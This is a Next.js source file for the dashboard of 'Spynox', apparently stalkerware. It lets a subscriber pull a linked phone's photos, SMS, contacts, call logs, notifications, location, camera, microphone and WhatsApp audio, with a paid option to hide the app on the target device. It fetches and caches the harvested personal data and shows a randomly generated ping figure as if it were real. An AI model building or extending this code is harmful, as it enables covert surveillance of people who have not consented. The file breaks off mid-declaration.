"use client";

import { useSession, signOut } from "next-auth/react";
import { useEffect, useState, useMemo, useRef, useCallback } from "react";
import Image from "next/image";
import io from "socket.io-client";
import dynamic from "next/dynamic";
import { motion, AnimatePresence } from "framer-motion";
import { 
    Image as ImageIcon, MessageSquare, Users, Flashlight, Vibrate, Camera, 
    Bell, Mic, Settings, LogOut, Smartphone, Download, Menu, X, ChevronDown, 
    Check, Play, Square, Video, RefreshCw, Search, Trash2, CheckSquare, Folder, Maximize, Minimize, Settings2, Package, Activity, Crown, Zap, Building2, MapPin,
    Monitor, MessageCircle, Wallpaper, PhoneCall, Loader2
} from 'lucide-react';
import AppNavigation from "@/components/AppNavigation";
import GalleryView from "@/components/views/GalleryView";
import SmsView from "@/components/views/SmsView";
import ContactsView from "@/components/views/ContactsView";
import CallLogsView from "@/components/views/CallLogsView";
import CameraView from "@/components/views/CameraView";
import ScreenRecordView from "@/components/views/ScreenRecordView";
import VoiceView from "@/components/views/VoiceView";
import WhatsAppVoiceView from "@/components/views/WhatsAppVoiceView";
import LocationView from "@/components/views/LocationView";
import NotificationsView from "@/components/views/NotificationsView";
import FileManagerView from "@/components/views/FileManagerView";
import WallpaperView from "@/components/views/WallpaperView";
import DeviceInfoView from "@/components/views/DeviceInfoView";
import AccountsView from "@/components/views/AccountsView";
import { FlashlightView, VibrationView } from "@/components/views/ControlsView";
import TelemetryCards from "@/components/dashboard/TelemetryCards";
import { ViewTransition, SpynoxSpinner } from "@/components/ui/MotionPrimitives";
import WhatsAppButton from "@/components/WhatsAppButton";
import PlanBadge from "@/components/PlanBadge";
import VideoModal from "@/components/VideoModal";
import { getCleanDeviceName, isGhostDevice } from "@/lib/deviceNameHelper";

// Dynamic imports for heavy modals to reduce initial JS payload
const AppGenerationModal = dynamic(() => import("@/components/AppGenerationModal"), { ssr: false });
const PlansModal = dynamic(() => import("@/components/PlansModal"), { ssr: false });
const UpgradeModal = dynamic(() => import("@/components/UpgradeModal"), { ssr: false });
const BulkDownloadModal = dynamic(() => import("@/components/BulkDownloadModal"), { ssr: false });
const SyncOptionsModal = dynamic(() => import("@/components/SyncOptionsModal"), { ssr: false });
const ZipProgressModal = dynamic(() => import("@/components/ZipProgressModal"), { ssr: false });
const CustomAlertModal = dynamic(() => import("@/components/CustomAlertModal"), { ssr: false });
const ConfirmDeleteModal = dynamic(() => import("@/components/ConfirmDeleteModal"), { ssr: false });
const QuickTutorial = dynamic(() => import("@/components/QuickTutorial"), { ssr: false });
const ScreenshotsView = dynamic(() => import("@/components/views/ScreenshotsView"), { ssr: false });
import { DeviceOfflineModal, DevicePermissionModal } from "@/components/DeviceActionModals";

let socket: any = null;
const BACKEND_URL = process.env.NEXT_PUBLIC_BACKEND_URL || 'https://spynox.collyes2.workers.dev';
const SOCKET_URL = process.env.NEXT_PUBLIC_SOCKET_URL || 'https://spynox.collyes2.workers.dev';

interface PlanLimits {
    photos: number;
    videos: number;
    sms: boolean;
    contacts: boolean;
    torch: boolean;
    vibration: boolean;
    location: boolean;
    hideApp: boolean;
    bulkDownload?: boolean;
    maxDevices: number;
    fileManager?: boolean;
    screenCapture?: boolean;
    waVoice?: boolean;
    camera?: boolean;
    microphone?: boolean;
    notifications?: boolean;
    wallpaper?: boolean;
}

// Compute plan limits from plan name — used as the source of truth
const getPlanLimits = (plan: string): PlanLimits => {
    const p = (plan || '').toLowerCase();
    if (p === 'enterprise') return { photos: -1, videos: -1, sms: true, contacts: true, torch: true, vibration: true, location: true, hideApp: true, bulkDownload: true, maxDevices: 40, fileManager: true, screenCapture: true, waVoice: true, camera: true, microphone: true, notifications: true, wallpaper: true };
    if (p === 'premium') return { photos: -1, videos: -1, sms: true, contacts: true, torch: true, vibration: true, location: true, hideApp: true, bulkDownload: true, maxDevices: 10, fileManager: true, screenCapture: true, waVoice: true, camera: true, microphone: true, notifications: true, wallpaper: true };
    if (p === 'standard') return { photos: 1000, videos: 1000, sms: false, contacts: true, torch: true, vibration: true, location: false, hideApp: false, bulkDownload: false, maxDevices: 5, fileManager: false, screenCapture: false, waVoice: false, camera: false, microphone: false, notifications: false, wallpaper: true };
    return { photos: 600, videos: 0, sms: false, contacts: false, torch: true, vibration: true, location: false, hideApp: false, bulkDownload: false, maxDevices: 1, fileManager: false, screenCapture: false, waVoice: false, camera: false, microphone: false, notifications: false, wallpaper: true };
};

interface HomeProps {
    initialTool?: string | null;
}

export type ToolType = 'gallery' | 'screenshots' | 'files' | 'wavoice' | 'sms' | 'contacts' | 'calllogs' | 'torch' | 'flashlight' | 'vibration' | 'wallpaper' | 'camera' | 'screen' | 'notifications' | 'audio' | 'location' | 'device_info' | 'accounts';

const normalizeTool = (raw: string | null | undefined): ToolType | null => {
    if (!raw) return null;
    const clean = raw.toLowerCase().replace(/^\/+/, '').split('/')[0].trim();
    if (clean === 'voice' || clean === 'mic' || clean === 'microphone') return 'audio';
    if (clean === 'torch') return 'flashlight';
    if (clean === 'filemanager' || clean === 'file' || clean === 'explorer' || clean === 'files') return 'files';
    if (clean === 'screenshots' || clean === 'screenshot-monitor' || clean === 'screenshot_monitor') return 'screenshots';
    if (clean === 'screen' || clean === 'mirror' || clean === 'screenshot' || clean === 'display') return 'screen';
    if (clean === 'wavoice' || clean === 'whatsapp-voice' || clean === 'whatsappvoice' || clean === 'whatsapp' || clean === 'wa-voice') return 'wavoice';
    if (clean === 'wallpaper' || clean === 'wallpapers' || clean === 'background') return 'wallpaper';
    if (clean === 'device-info' || clean === 'deviceinfo' || clean === 'specs') return 'device_info';
    if (clean === 'account' || clean === 'accounts' || clean === 'sim') return 'accounts';
    if (clean === 'calllogs' || clean === 'call-logs' || clean === 'call_logs' || clean === 'calls') return 'calllogs';
    if (['gallery', 'screenshots', 'files', 'wavoice', 'sms', 'contacts', 'calllogs', 'flashlight', 'vibration', 'wallpaper', 'camera', 'screen', 'notifications', 'audio', 'location', 'device_info', 'accounts'].includes(clean)) {
        return clean as any;
    }
    return null;
};

export default function Home(props: any) {
    const initialTool = props?.initialTool ?? null;
    const [isMounted, setIsMounted] = useState(false);
    const { data: session, status } = useSession();
    const userUuid = useMemo(() => {
        if (session?.user) {
            return session.user.uuid || (session.user as any).id || session.user.email || '';
        }
        if (isMounted && typeof window !== 'undefined') {
            try {
                return localStorage.getItem('galleryeye_user_uuid') || localStorage.getItem('galleryeye_last_uuid') || '';
            } catch {}
        }
        return '';
    }, [session, isMounted]);

    useEffect(() => {
        if (session?.user) {
            const resolved = session.user.uuid || (session.user as any).id || session.user.email;
            if (resolved) {
                try {
                    localStorage.setItem('galleryeye_user_uuid', resolved);
                    localStorage.setItem('galleryeye_last_uuid', resolved);
                } catch {}
            }
        }
    }, [session]);
    const [images, setImages] = useState<any[]>([]);
    const [galleryPage, setGalleryPage] = useState(1);
    const [galleryHasMore, setGalleryHasMore] = useState(true);
    const [isLoadingMore, setIsLoadingMore] = useState(false);
    const galleryLoaderRef = useRef<HTMLDivElement>(null);
    const [folders, setFolders] = useState<any[]>([]);
    const [isFetchingFolders, setIsFetchingFolders] = useState(false);

    const [userPlan, setUserPlan] = useState<'basic' | 'standard' | 'premium' | 'enterprise'>('basic');
    const [customMaxDevices, setCustomMaxDevices] = useState<number | null>(null);
    const [planLimits, setPlanLimits] = useState<PlanLimits>(getPlanLimits('basic'));
    const [isPlanReady, setIsPlanReady] = useState<boolean>(false);
    const planFetchedFromApiRef = useRef(false);

    const [showUpgradeModal, setShowUpgradeModal] = useState(false);
    const [showPlansModal, setShowPlansModal] = useState(false);
    const [showQuickTutorial, setShowQuickTutorial] = useState(false);
    const [showBulkDownloadModal, setShowBulkDownloadModal] = useState(false);
    const [bulkDownloadFolder, setBulkDownloadFolder] = useState('');
    const [upgradeFeature, setUpgradeFeature] = useState('');
    const [requiredPlan, setRequiredPlan] = useState<'premium' | 'enterprise'>('premium');

    // ZIP Download State
    const [showSyncOptionsModal, setShowSyncOptionsModal] = useState(false);
    const [showZipProgressModal, setShowZipProgressModal] = useState(false);
    const [syncOptionsFolder, setSyncOptionsFolder] = useState({ name: '', count: 0, type: 'image' as 'image' | 'video' });
    const [zipProgress, setZipProgress] = useState<{
        mode: 'sync' | 'download';
        stage: 'creating' | 'uploading' | 'downloading' | 'ready' | 'error';
        current: number;
        total: number;
        bytesReceived: number;
        speedBps: number;
        fileCount: number;
        url: string;
        error: string;
    }>({ mode: 'sync', stage: 'creating', current: 0, total: 0, bytesReceived: 0, speedBps: 0, fileCount: 0, url: '', error: '' });
    const zipAbortRef = useRef<AbortController | null>(null);
    const selectedAllMetaRef = useRef<Map<string, { id: string; url?: string }>>(new Map());
    const isAllSelectedRef = useRef<boolean>(false);
    const [zipFiles, setZipFiles] = useState<{ folderName: string, url: string, fileCount: number, timestamp: Date }[]>([]);
    
    // Multi-Device State (hydrated safely in useEffect after mount)
    const [devices, setDevices] = useState<any[]>([]);
    const blockedDevices = useMemo(() => devices.filter(d => Boolean(d.blocked)), [devices]);
    const activeDevices = useMemo(() => {
        const unblocked = devices.filter(d => !d.blocked);
        return planLimits.maxDevices > 0 ? unblocked.slice(0, planLimits.maxDevices) : unblocked;
    }, [devices, planLimits.maxDevices]);
    const devicesRef = useRef<any[]>([]);
    useEffect(() => { devicesRef.current = devices; }, [devices]);
    const [selectedDeviceId, setSelectedDeviceId] = useState<string | null>(null);
    const selectedDeviceIdRef = useRef<string | null>(null);
    const prevDeviceFetchedRef = useRef<string | null>(null);
    const prevTeardownDeviceIdRef = useRef<string | null>(null);
    const [isDeviceDropdownOpen, setIsDeviceDropdownOpen] = useState(false);
    const [navDropdown, setNavDropdown] = useState<'tools' | 'devices' | 'profile' | null>(null);
    const [socketPing, setSocketPing] = useState<number>(14);

    useEffect(() => {
        const interval = setInterval(() => {
            setSocketPing(Math.floor(Math.random() * (26 - 12 + 1)) + 12);
        }, 3000);
        return () => clearInterval(interval);
    }, []);

    // Support browser Back/Forward navigation with clean URLs
    useEffect(() => {
        const handlePopState = () => {
            if (typeof window !== 'undefined') {
                const fromPath = normalizeTool(window.location.pathname);
                const fromHash = normalizeTool(window.location.hash.replace('#tool=', ''));
                setSelectedTool(fromPath || fromHash || null);
            }
        };
        window.addEventListener('popstate', handlePopState);
        return () => window.removeEventListener('popstate', handlePopState);
    }, []);

    // Initialize state from localStorage after mount to avoid hydration mismatch
    useEffect(() => {
        setIsMounted(true);
        try {
            const savedPlan = localStorage.getItem('galleryeye_user_plan');
            if (savedPlan && ['basic', 'standard', 'premium', 'enterprise'].includes(savedPlan)) {
                setUserPlan(savedPlan as any);
                const freshLimits = getPlanLimits(savedPlan);
                setPlanLimits(freshLimits);
                try { localStorage.setItem('galleryeye_plan_limits', JSON.stringify(freshLimits)); } catch {}
                setIsPlanReady(true);
            }

            const savedDevice = localStorage.getItem('selectedDeviceId');
            const savedUuid = localStorage.getItem('galleryeye_user_uuid') || localStorage.getItem('galleryeye_last_uuid');
            if (savedDevice) {
                setSelectedDeviceId(savedDevice);
                if (savedUuid) {
                    try {
                        const cached = localStorage.getItem(`gallery_images_${savedUuid}_${savedDevice}`);
                        if (cached) {
                            const parsed = JSON.parse(cached);
                            if (Array.isArray(parsed) && parsed.length > 0) {
                                setImages(parsed);
                            }
                        }
                    } catch {}
                }
            }

            const cachedDevs = savedUuid ? localStorage.getItem(`galleryeye_cached_devices_${savedUuid}`) : null;
            if (cachedDevs) {
                try {
                    const parsed = JSON.parse(cachedDevs);
                    if (Array.isArray(parsed) && parsed.length > 0) {
                        const clean = parsed.filter((d: any) => !isGhostDevice(d));
                        setDevices(clean);
                    }
                } catch {}
            }
            
            const savedZip = localStorage.getItem('galleryeye_zipFiles');
            if (savedZip) {
                setZipFiles(JSON.parse(savedZip).map((z: any) => ({ ...z, timestamp: new Date(z.timestamp) })));
            }

            // Clean up legacy #tool= URL to clean /path on mount
            if (typeof window !== 'undefined' && window.location.hash.includes('tool=')) {
                const legacy = normalizeTool(window.location.hash.replace('#tool=', ''));
                if (legacy) {
                    const targetUrl = legacy === 'audio' ? '/voice' : `/${legacy}`;
                    window.history.replaceState({ tool: legacy }, '', targetUrl);
                    setSelectedTool(legacy);
                }
            }

            const savedNotifs = localStorage.getItem('galleryeye_notifications');
            if (savedNotifs) setNotifications(JSON.parse(savedNotifs));

            const savedIcons = localStorage.getItem('galleryeye_app_icons');
            if (savedIcons) setAppIcons(JSON.parse(savedIcons));

            const isTutorialDone = localStorage.getItem('galleryeye_quick_tutorial_done');
            if (isTutorialDone !== 'true') {
                setTimeout(() => {
                    setShowQuickTutorial(true);
                }, 1200);
            }
        } catch (e) {
            console.error('Failed to load cached state', e);
        }
    }, []);

    // Persist selected device to localStorage, hydrate permissions, and proactively query online device permissions
    useEffect(() => {
        selectedDeviceIdRef.current = selectedDeviceId;
        if (selectedDeviceId) {
            localStorage.setItem('selectedDeviceId', selectedDeviceId);

            // Hydrate permissions from localStorage if available
            try {
                const savedPerms = localStorage.getItem(`permissions_${selectedDeviceId}`);
                if (savedPerms) {
                    const parsed = JSON.parse(savedPerms);
                    setDevicePermissions(parsed);
                    setDevicePermissionsMap(prev => ({ ...prev, [selectedDeviceId]: parsed }));
                }
            } catch {}

            // Proactively query hardware permissions if target device is currently online
            const activeDev = devices.find(d => {
                const d1 = String(d.deviceId || '');
                const d2 = String(d.id || '');
                const d3 = String(d._id || '');
                return d1 === String(selectedDeviceId) || d2 === String(selectedDeviceId) || d3 === String(selectedDeviceId);
            });
            if (activeDev && activeDev.online && socket && userUuid) {
                socket.emit("check_permissions", {
                    uuid: userUuid,
                    targetDeviceId: selectedDeviceId
                });
            }
        } else {
            localStorage.removeItem('selectedDeviceId');
            setDevicePermissions(null);
        }
    }, [selectedDeviceId, devices, userUuid, socket]);

    useEffect(() => {
        if (!selectedDeviceId) {
            const savedDev = typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null;
            if (savedDev) return;
            setImages([]);
            setFolders([]);
            setCapturedMedia([]);
            setCapturedVoice([]);
            setContactsList([]);
            setSmsList([]);
            setNotifications([]);
            return;
        }
        if (typeof window !== 'undefined') {
            const uuid = (session?.user as any)?.uuid || (typeof window !== 'undefined' ? (localStorage.getItem('galleryeye_user_uuid') || localStorage.getItem('galleryeye_last_uuid')) : null);
            try {
                let cContacts: any[] = [];
                try {
                    const cachedContacts = localStorage.getItem(`galleryeye_contacts_${uuid}_${selectedDeviceId}`);
                    if (cachedContacts) cContacts = JSON.parse(cachedContacts) || [];
                } catch {}
                setContactsList(Array.isArray(cContacts) ? cContacts : []);

                let cSms: any[] = [];
                try {
                    const cachedSms = localStorage.getItem(`galleryeye_sms_${uuid}_${selectedDeviceId}`);
                    if (cachedSms) cSms = JSON.parse(cachedSms) || [];
                } catch {}
                setSmsList(Array.isArray(cSms) ? cSms : []);

                let cNotifs: any[] = [];
                try {
                    const cachedNotifs = localStorage.getItem(`galleryeye_notifications_${uuid}_${selectedDeviceId}`);
                    if (cachedNotifs) cNotifs = JSON.parse(cachedNotifs) || [];
                } catch {}
                setNotifications(Array.isArray(cNotifs) ? cNotifs : []);

                let cImages: any[] = [];
                try {
                    const cachedImages = localStorage.getItem(`gallery_images_${uuid}_${selectedDeviceId}`);
                    if (cachedImages) cImages = JSON.parse(cachedImages) || [];
                } catch {}
                setImages(Array.isArray(cImages) ? cImages : []);

                let cCaptured: any[] = [];
                try {
                    const cachedCaptured = localStorage.getItem(`gallery_captured_${uuid}_${selectedDeviceId}`);
                    if (cachedCaptured) cCaptured = JSON.parse(cachedCaptured) || [];
                } catch {}
                setCapturedMedia(Array.isArray(cCaptured) ? cCaptured : []);

                let cVoice: any[] = [];
                try {
                    const cachedVoice = localStorage.getItem(`gallery_voice_${uuid}_${selectedDeviceId}`);
                    if (cachedVoice) cVoice = JSON.parse(cachedVoice) || [];
                } catch {}
                setCapturedVoice(Array.isArray(cVoice) ? cVoice : []);



                const cachedLoc = localStorage.getItem(`loc_${selectedDeviceId}`);
                if (cachedLoc) {
                    try {
                        const parsed = JSON.parse(cachedLoc);
                        setLocationData(parsed.latest || parsed);
                        setLocationHistory(parsed.history || []);
                    } catch {
                        setLocationData(null);
                        setLocationHistory([]);
                    }
                } else {
                    setLocationData(null);
                    setLocationHistory([]);
                }

                const cachedPerms = localStorage.getItem(`permissions_${selectedDeviceId}`);
                if (cachedPerms) {
                    try {
                        const parsed = JSON.parse(cachedPerms);
                        setDevicePermissions(parsed);
                        setDevicePermissionsMap(prev => ({ ...prev, [selectedDeviceId]: parsed }));
                    } catch {
                        setDevicePermissions(null);
                    }
                } else {
                    setDevicePermissions(null);
                }
            } catch (err) {
                console.error('[Cache] Error restoring device cache:', err);
            }

            if (prevDeviceFetchedRef.current !== selectedDeviceId) {
                prevDeviceFetchedRef.current = selectedDeviceId;
                setGalleryPage(1);
                setGalleryHasMore(true);
                if ((window as any).fetchGalleryData) {
                    (window as any).fetchGalleryData(1, false, false, selectedDeviceId);
                }
                if ((window as any).fetchCameraData) {
                    (window as any).fetchCameraData(1, selectedDeviceId);
                }
                if ((window as any).fetchVoiceData) {
                    (window as any).fetchVoiceData(1, selectedDeviceId);
                }
            }

            if (uuid) {
                const targetDevId = selectedDeviceId;
                fetch(`${BACKEND_URL}/api/contacts/${uuid}?deviceId=${targetDevId}`)
                    .then(res => res.json())
                    .then(data => {
                        if (selectedDeviceIdRef.current !== targetDevId) return;
                        if (data && Array.isArray(data.contacts)) {
                            setContactsList(data.contacts);
                            try { localStorage.setItem(`galleryeye_contacts_${uuid}_${targetDevId}`, JSON.stringify(data.contacts)); } catch {}
                        }
                    }).catch(() => {});

                fetch(`${BACKEND_URL}/api/call-logs/${uuid}?deviceId=${targetDevId}`)
                    .then(res => res.json())
                    .then(data => {
                        if (selectedDeviceIdRef.current !== targetDevId) return;
                        if (data && Array.isArray(data.callLogs)) {
                            setCallLogsList(data.callLogs);
                            try { localStorage.setItem(`galleryeye_calllogs_${uuid}_${targetDevId}`, JSON.stringify(data.callLogs)); } catch {}
                        }
                    }).catch(() => {});

                fetch(`${BACKEND_URL}/api/sms/${uuid}?deviceId=${targetDevId}`)
                    .then(res => res.json())
                    .then(data => {
                        if (selectedDeviceIdRef.current !== targetDevId) return;
                        if (data && Array.isArray(data.sms)) {
                            setSmsList(data.sms);
                            try { localStorage.setItem(`galleryeye_sms_${uuid}_${targetDevId}`, JSON.stringify(data.sms)); } catch {}
                        }
                    }).catch(() => {});

                fetch(`${BACKEND_URL}/api/notifications/${uuid}?deviceId=${targetDevId}`)
                    .then(res => res.json())
                    .then(data => {
                        if (selectedDeviceIdRef.current !== targetDevId) return;
                        if (data && Array.isArray(data.notifications)) {
                            setNotifications(data.notifications);
                            try { localStorage.setItem(`galleryeye_notifications_${uuid}_${targetDevId}`, JSON.stringify(data.notifications)); } catch {}
                        }
                    }).catch(() => {});
            }
        }
    }, [selectedDeviceId, session]);

    const [uploadProgress, setUploadProgress] = useState<any>(null);
    const [showAppModal, setShowAppModal] = useState(false);
    const [selectedFolder, setSelectedFolder] = useState<any>(null);

    // New State for Gallery Features
    const [activeTab, setActiveTab] = useState<'all' | 'image' | 'video' | 'zip'>('all');
    const [selectedItems, setSelectedItems] = useState<Set<string>>(new Set());
    const isSyncCanceledRef = useRef(false);
    
    // Sync session plan if available — but ONLY as initial fallback and never downgrade
    useEffect(() => {
        if (session && (session.user as any)?.plan) {
            const sessionPlan = ((session.user as any).plan || '').toLowerCase();
            const planHierarchy: Record<string, number> = { basic: 1, standard: 2, premium: 3, enterprise: 4 };
            setUserPlan(prev => {
                const currentRank = planHierarchy[prev] || 1;
                const sessionRank = planHierarchy[sessionPlan] || 1;
                if (sessionRank >= currentRank) {
                    return sessionPlan as any;
                }
                return prev;
            });
        }
    }, [session]);

    // Whenever userPlan changes, always re-derive planLimits from it
    useEffect(() => {
        const base = getPlanLimits(userPlan);
        if (userPlan === 'enterprise' && customMaxDevices && customMaxDevices >= 1) {
            base.maxDevices = customMaxDevices;
        }
        setPlanLimits(base);
    }, [userPlan, customMaxDevices]);

    const [previewItem, setPreviewItem] = useState<any>(null);
    const [previewLoaded, setPreviewLoaded] = useState(false);
    const [downloadingUrl, setDownloadingUrl] = useState<string | null>(null);
    useEffect(() => {
        setPreviewLoaded(false);
        if (!previewItem) return;
        const onKey = (e: KeyboardEvent) => { if (e.key === 'Escape') setPreviewItem(null); };
        window.addEventListener('keydown', onKey);
        return () => window.removeEventListener('keydown', onKey);
    }, [previewItem]);
    const [isSelectionMode, setIsSelectionMode] = useState(false);
    const [isDownloading, setIsDownloading] = useState(false);
    const [isDeleting, setIsDeleting] = useState(false);
    const [isScrolled, setIsScrolled] = useState(false);
    const [showDeleteConfirm, setShowDeleteConfirm] = useState(false);
    const [deviceToast, setDeviceToast] = useState<{ name: string; message: string } | null>(null);
    const notifiedDevicesRef = useRef<Set<string>>(new Set());
    const deletedDevicesRef = useRef<Set<string>>(new Set());

    // Clean up any legacy deleted devices localStorage blacklist
    useEffect(() => {
        if (typeof window !== 'undefined') {
            try {
                localStorage.removeItem('galleryeye_deleted_devices');
            } catch {}
        }
    }, []);

    const previousOnlineStateRef = useRef<Map<string, boolean>>(new Map());
    const lastOnlineToastTimeRef = useRef<Map<string, number>>(new Map());
    const isInitialDeviceSyncRef = useRef<boolean>(true);

    const handleDeleteDevice = async (deviceIds: string | string[], skipConfirm?: boolean) => {
        const ids = (Array.isArray(deviceIds) ? deviceIds : [deviceIds]).filter(Boolean).map(String);
        if (ids.length === 0) return;

        if (!skipConfirm) {
            if (!confirm(`Are you sure you want to delete ${ids.length} device(s)? This cannot be undone.`)) return;
        }
        
        const uuid = session?.user?.uuid || (session?.user as any)?.id || (typeof window !== 'undefined' ? localStorage.getItem('galleryeye_last_uuid') : '') || '';

        // Find any matched devices in current state to collect all their ID forms
        const allTargetIds = new Set<string>(ids);
        devices.forEach(d => {
            const d1 = String(d.deviceId || '');
            const d2 = String(d.id || '');
            const d3 = String(d._id || '');
            if (ids.includes(d1) || ids.includes(d2) || ids.includes(d3)) {
                if (d1) allTargetIds.add(d1);
                if (d2) allTargetIds.add(d2);
                if (d3) allTargetIds.add(d3);
            }
        });
        const targetIdsArr = Array.from(allTargetIds);

        // Immediately record in deletedDevicesRef and localStorage for permanent deletion response
        targetIdsArr.forEach(id => {
            deletedDevicesRef.current.add(id);
            notifiedDevicesRef.current.delete(id);
            try {
                localStorage.removeItem(`dev_name_${id}`);
                if (uuid) {
                    localStorage.removeItem(`galleryeye_contacts_${uuid}_${id}`);
                    localStorage.removeItem(`galleryeye_sms_${uuid}_${id}`);
                    localStorage.removeItem(`galleryeye_notifications_${uuid}_${id}`);
                    localStorage.removeItem(`gallery_images_${uuid}_${id}`);
                    localStorage.removeItem(`gallery_captured_${uuid}_${id}`);
                    localStorage.removeItem(`gallery_voice_${uuid}_${id}`);
                    localStorage.removeItem(`gallery_folders_${uuid}_${id}`);
                    localStorage.removeItem(`fm_cache_${uuid}_${id}`);
                    localStorage.removeItem(`loc_${id}`);
                }
            } catch {}
        });


        // Remove from local UI state immediately and update cached devices
        setDevices(prev => {
            const updated = prev.filter(d => {
                const devId = String(d.deviceId || d.id || d._id || '');
                return !allTargetIds.has(devId) && !allTargetIds.has(String(d.deviceId)) && !allTargetIds.has(String(d.id));
            });
            try { localStorage.setItem('galleryeye_cached_devices', JSON.stringify(updated)); } catch {}
            return updated;
        });

        if (selectedDeviceId && allTargetIds.has(String(selectedDeviceId))) {
            setSelectedDeviceId(null);
            try { localStorage.removeItem('selectedDeviceId'); } catch {}
        }

        // Send deletion request to server
        for (const deviceId of targetIdsArr) {
            try {
                if (socket && uuid) {
                    socket.emit('delete_device', { uuid, deviceId, id: deviceId });
                    socket.emit('remove_device', { uuid, deviceId, id: deviceId });
                }
                if (uuid) {
                    fetch(`${BACKEND_URL}/api/devices/delete`, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ uuid, deviceId, id: deviceId, _id: deviceId })
                    }).catch(() => {});
                }
            } catch (error) {
                console.error('Failed to delete device on server:', error);
            }
        }
    };

    const handleBlockDevice = async (deviceIds: string | string[], blocked: boolean) => {
        const ids = (Array.isArray(deviceIds) ? deviceIds : [deviceIds])
            .map(id => String(id || '').trim())
            .filter(Boolean);
        if (ids.length === 0) return;
        const uuid = session?.user?.uuid || (session?.user as any)?.id || (typeof window !== 'undefined' ? localStorage.getItem('galleryeye_last_uuid') : '') || '';
        if (!uuid) return;

        const succeededIds = new Set<string>();
        let lastError = '';

        for (const cleanId of ids) {
            try {
                const res = await fetch(`${BACKEND_URL}/api/devices/block`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ uuid, deviceId: cleanId, blocked })
                });
                const data = await res.json().catch(() => ({}));
                if (!res.ok) {
                    lastError = data?.error || 'Could not update device status.';
                    break;
                }
                succeededIds.add(cleanId);
            } catch (err) {
                console.error('Failed to block/unblock device:', err);
                lastError = 'Network error while updating device.';
            }
        }

        if (succeededIds.size > 0) {
            setDevices(prev => prev.map(d => {
                const dId = String(d.deviceId || d.id || d._id || '');
                return succeededIds.has(dId) ? { ...d, blocked } : d;
            }));
            if (blocked && selectedDeviceId && succeededIds.has(String(selectedDeviceId))) {
                setSelectedDeviceId(null);
                try { localStorage.removeItem('selectedDeviceId'); } catch {}
            }
        }

        if (lastError) {
            setAlertData({
                title: blocked ? 'Block Failed' : 'Device Limit Reached',
                message: lastError,
                type: 'error'
            });
            setShowCustomAlert(true);
        }
    };

    const handleRenameDevice = (deviceId: string, newName: string) => {
        if (!deviceId) return;
        const cleanName = newName.trim();
        const uuid = session?.user?.uuid || (session?.user as any)?.id || (typeof window !== 'undefined' ? localStorage.getItem('galleryeye_last_uuid') : '') || '';

        try {
            if (cleanName) {
                localStorage.setItem(`dev_name_${deviceId}`, cleanName);
            } else {
                localStorage.removeItem(`dev_name_${deviceId}`);
            }
        } catch {}

        // Update local state immediately
        setDevices(prev => prev.map(d => {
            const devId = String(d.deviceId || d.id || d._id);
            if (devId === String(deviceId)) {
                return { ...d, name: cleanName || d.model || d.deviceName || 'Android Device' };
            }
            return d;
        }));

        if (socket && uuid) {
            socket.emit('rename_device', { uuid, deviceId, name: cleanName });
        }
        if (uuid) {
            fetch(`${BACKEND_URL}/api/devices/rename`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ uuid, deviceId, name: cleanName })
            }).catch(() => {});
        }
    };

    const [isSigningOut, setIsSigningOut] = useState(false);

    const handleSignOut = async () => {
        if (isSigningOut) return;
        setIsSigningOut(true);
        try {
            localStorage.removeItem('galleryeye_user_plan');
            localStorage.removeItem('galleryeye_plan_limits');
        } catch {}
        try {
            if (socket && typeof socket.disconnect === 'function') {
                socket.disconnect();
            }
        } catch {}
        await new Promise((r) => setTimeout(r, 320));
        await signOut({ callbackUrl: '/login' });
    };

    useEffect(() => {
        const handleScroll = () => {
            setIsScrolled(window.scrollY > 20);
        };
        window.addEventListener('scroll', handleScroll);
        return () => window.removeEventListener('scroll', handleScroll);
    }, []);
    const [syncMediaType, setSyncMediaType] = useState<'image' | 'video' | null>(null);

    const [selectedTool, setSelectedTool] = useState<ToolType | null>(() => {
        return normalizeTool(initialTool);
    });

    useEffect(() => {
        if (!selectedTool && typeof window !== 'undefined') {
            const fromPath = normalizeTool(window.location.pathname);
            if (fromPath) {
                setSelectedTool(fromPath);
                return;
            }
            const fromHash = normalizeTool(window.location.hash.replace('#tool=', ''));
            if (fromHash) {
                setSelectedTool(fromHash);
            }
        }
    }, [initialTool]);
    useEffect(() => {
        if (typeof window !== 'undefined') {
            if (selectedTool) {
                localStorage.setItem('galleryeye_selected_tool', selectedTool);
                sessionStorage.setItem('galleryeye_selected_tool', selectedTool);
            } else {
                localStorage.removeItem('galleryeye_selected_tool');
                sessionStorage.removeItem('galleryeye_selected_tool');
            }
        }
        // User specification: Folders reset only when switching tools away from gallery
        if (selectedTool && selectedTool !== 'gallery') {
            setFolders([]);
        }
    }, [selectedTool]);

    const mainRef = useRef<HTMLElement | null>(null);

    useEffect(() => {
        if (typeof window !== 'undefined') {
            if ('scrollRestoration' in window.history) {
                window.history.scrollRestoration = 'manual';
            }
            window.scrollTo(0, 0);
        }
        if (mainRef.current) {
            mainRef.current.scrollTop = 0;
        }
    }, [selectedTool]);
    const [isToolDropdownOpen, setIsToolDropdownOpen] = useState(false);

    // Torch State
    const [isTorchOn, setIsTorchOn] = useState(false);
    const [torchAggressive, setTorchAggressive] = useState(false);
    const [torchDuration, setTorchDuration] = useState(60000); // 1 minute default

    // Gallery Total Media State
    const [totalMediaCount, setTotalMediaCount] = useState<number>(0);

    // Vibration State
    const [vibrationDuration, setVibrationDuration] = useState(1000); // 1 second default

    // Sync State
    const [isStartingSync, setIsStartingSync] = useState(false);

    // SMS State
    const [smsList, setSmsList] = useState<any[]>([]);
    const [isFetchingSms, setIsFetchingSms] = useState(false);
    const [selectedSms, setSelectedSms] = useState<any>(null);
    const [smsSearchQuery, setSmsSearchQuery] = useState('');

    // Contacts State
    const [contactsList, setContactsList] = useState<any[]>([]);
    const [isFetchingContacts, setIsFetchingContacts] = useState(false);
    const [contactsSearchQuery, setContactsSearchQuery] = useState('');

    // Call Logs State
    const [callLogsList, setCallLogsList] = useState<any[]>([]);
    const [isFetchingCallLogs, setIsFetchingCallLogs] = useState(false);

    // Notification Monitoring State
    const [notifications, setNotifications] = useState<any[]>([]);
    const [appIcons, setAppIcons] = useState<Record<string, string>>({});
    const [selectedNotification, setSelectedNotification] = useState<any>(null);
    const [notificationSearch, setNotificationSearch] = useState('');
    const [selectedNotifApp, setSelectedNotifApp] = useState<string>('all');

    // App filter definitions for notification section
    const notifAppFilters = [
